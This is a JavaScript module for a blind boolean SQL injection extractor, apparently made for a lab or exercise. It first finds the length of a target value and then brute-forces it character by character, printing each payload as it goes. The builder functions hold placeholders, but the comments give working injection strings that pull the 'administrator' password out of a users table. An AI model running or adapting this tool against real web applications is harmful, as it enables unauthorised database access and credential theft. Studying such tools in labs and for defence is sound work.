import { sendBooleanRequest } from "./requester.js";
import { config } from "./config.js";

/*
    IMPORTANT:
    Insert your authorized boolean SQL condition
    inside these builder functions.
*/

function buildLengthPayload(length) {
    return `YOUR_BOOLEAN_LENGTH_CONDITION_${length}`;
    //EXAMPLE: return `xyz' OR (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)=${length})='a`;
}

function buildCharacterPayload(position, char) {
    return `YOUR_BOOLEAN_CHARACTER_CONDITION_${position}_${char}`;
    //EXAMPLE: return `xyz' OR(SELECT SUBSTRING(password,${position},1) FROM users WHERE username='administrator')='${char}`;
}

export async function discoverLength() {

    console.log("Discovering length...");

    for (let i = 1; i <= config.maxLength; i++) {

        const payload = buildLengthPayload(i);
        const result = await sendBooleanRequest(payload);

        console.log(`Length > ${i}: ${result}`);

        if (result) {
            console.log(`✔ Length found: ${i}`);
            return i;
        }
    }

    throw new Error("Length not found within max range");
}

export async function extractValue(length) {

    console.log("Extracting value...");
    let extracted = "";

    for (let position = 1; position <= length; position++) {

        for (let char of config.charset) {

            const payload = buildCharacterPayload(position, char);
            console.log(`Payload .... ${payload}`);
            const result = await sendBooleanRequest(payload);

            if (result) {
                extracted += char;
                console.log(`Position ${position}: ${char}`);
                break;
            }
        }
    }

    console.log("✔ Extraction complete");
    return extracted;
}
